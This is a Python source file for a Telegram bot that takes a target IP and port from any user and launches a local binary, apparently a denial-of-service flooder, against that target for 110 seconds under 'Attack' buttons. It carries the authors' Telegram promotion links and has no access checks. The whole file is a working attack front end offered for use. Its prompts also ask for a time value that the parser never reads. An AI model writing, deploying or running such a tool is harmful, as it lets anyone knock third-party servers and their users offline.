import subprocess
import logging
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, ContextTypes, filters
from patelji import TOKEN   # Import the TOKEN variable  

# Set up logging
logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
                    level=logging.INFO)

# Path to your binary
BINARY_PATH = "./patelji"

# Global variables
process = None
target_ip = None
target_port = None
attack_time = 110  # Default attack time set to 110 seconds

# Start command: Show Attack button
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [[InlineKeyboardButton("🚀 Attack 🚀", callback_data='attack')]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text("🚀 Press the Attack button to start the attack 🚀", reply_markup=reply_markup)

# Handle button clicks
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == 'attack':
        await query.message.reply_text("By @LSR_RAJPUT Please enter the target, port, and time in the format:\n<target> <port> <time> 🚀🚀")

# Handle target and port input
async def handle_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global target_ip, target_port, attack_time

    if update.message is None:
        await update.callback_query.message.reply_text("Please enter the target and port in the format: <target> <port> 🚀🚀 https://t.me/DC_MODX")
        return

    try:
        # Expected input: <target> <port>
        target, port = update.message.text.split()
        target_ip = target
        target_port = int(port)

        # Attack time is fixed to 110 seconds
        attack_time = 110

        # Show Start and Reset buttons after input is received
        keyboard = [
            [InlineKeyboardButton("Start Attack 🚀", callback_data='start_attack')],
            [InlineKeyboardButton("Reset Attack 🔄", callback_data='reset_attack')]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(f"Target: {target_ip}, Port: {target_port}, Time: {attack_time} seconds configured.\n\nNow choose an action:\n https://t.me/patel_ji47", reply_markup=reply_markup)
    except ValueError:
        await update.message.reply_text("❌ Invalid format. Please enter in the format: \n<target> <port> 🚀🚀")

# Start the attack
async def start_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global process, target_ip, target_port, attack_time
    if not target_ip or not target_port or not attack_time:
        await update.callback_query.message.reply_text("Please configure the target and port first.")
        return

    if process and process.poll() is None:
        await update.callback_query.message.reply_text("Attack is already running.")
        return

    try:
        # Run the binary with target, port, and time
        process = subprocess.Popen([BINARY_PATH, target_ip, str(target_port), str(attack_time)], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        await update.callback_query.message.reply_text(f"🚀 Attack started on {target_ip}:{target_port} for {attack_time} seconds \nFeedBack send 💬 : https://t.me/LSR_RAJPUT")
    except Exception as e:
        await update.callback_query.message.reply_text(f"Error starting attack: {e}\n Files ka name galt h\n github me jakar check kro files ka name kaisa hona chahiye 📛\n \n patelji \n patelji.py \n patelji.sh ")
        logging.error(f"Error starting attack: {e}")

# Reset the attack
async def reset_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global process, target_ip, target_port, attack_time
    if process and process.poll() is None:
        process.terminate()
        process.wait()

    target_ip = None
    target_port = None
    attack_time = 110  # Resetting attack time to default 110 seconds
    await update.callback_query.message.reply_text("Attack reset. By https://t.me/LSR_RAJPUT Please enter the target and port in the format: <target> <port> 🚀")

# Button action handler for start/reset actions
async def button_callback_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == 'start_attack':
        await start_attack(update, context)
    elif query.data == 'reset_attack':
        await reset_attack(update, context)

# Main function to start the bot
def main():
    # Create Application object with your bot's token
    application = Application.builder().token(TOKEN).build()

    # Register command handler for /start
    application.add_handler(CommandHandler("start", start))

    # Register button handler
    application.add_handler(CallbackQueryHandler(button_handler, pattern='^attack$'))
    application.add_handler(CallbackQueryHandler(button_callback_handler, pattern='^(start_attack|reset_attack)$'))

    # Register message handler to handle input for target and port
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_input))

    # Start the bot
    application.run_polling()

if __name__ == "__main__":
    main()